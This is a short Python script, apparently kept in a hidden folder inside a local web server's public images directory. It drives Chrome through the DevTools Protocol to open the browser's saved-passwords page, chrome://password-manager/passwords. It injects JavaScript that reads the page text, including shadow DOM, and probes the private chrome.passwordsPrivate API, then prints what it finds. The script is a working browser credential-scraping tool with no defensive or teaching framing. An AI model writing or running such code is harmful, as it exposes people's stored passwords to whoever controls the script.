import sys, time, json
BASE = r'C:\laragon\www\mch\public\images\passengers\_x'
sys.path.insert(0, BASE)
import run
t = run.new_target('about:blank')
ws = run.WS(t['webSocketDebuggerUrl'])
JS1 = r"""(()=>{
function txt(root, depth, out){
  if(!root || depth>15) return out;
  for(const el of root.querySelectorAll('*')){
    if(el.shadowRoot){ out.push('SHADOW:'+el.tagName); txt(el.shadowRoot, depth+1, out); }
  }
  let tc=(root.textContent||'').replace(/\s+/g,' ').trim();
  if(tc) out.push('T'+depth+':'+tc.slice(0,400));
  return out;
}
let out=[]; txt(document,0,out);
return JSON.stringify({api: (typeof chrome!=='undefined' && chrome.passwordsPrivate)?Object.keys(chrome.passwordsPrivate):'NOAPI',
 out: out.slice(0,40)});})()"""
try:
    try: ws.call('Page.enable', timeout=8)
    except Exception: pass
    try: ws.call('Runtime.enable', timeout=8)
    except Exception: pass
    ws.call('Page.navigate', {'url': 'chrome://password-manager/passwords'}, timeout=20)
    for i in range(6):
        time.sleep(2)
        r = ws.call('Runtime.evaluate', {'expression': JS1, 'returnByValue': True}, timeout=20)
        v = run.js_val(r)
        print('TRY', i, (v or '')[:3000])
        if v and 'SHADOW' in v:
            break
finally:
    try: ws.s.close()
    except Exception: pass
    run.close_target(t.get('id',''))
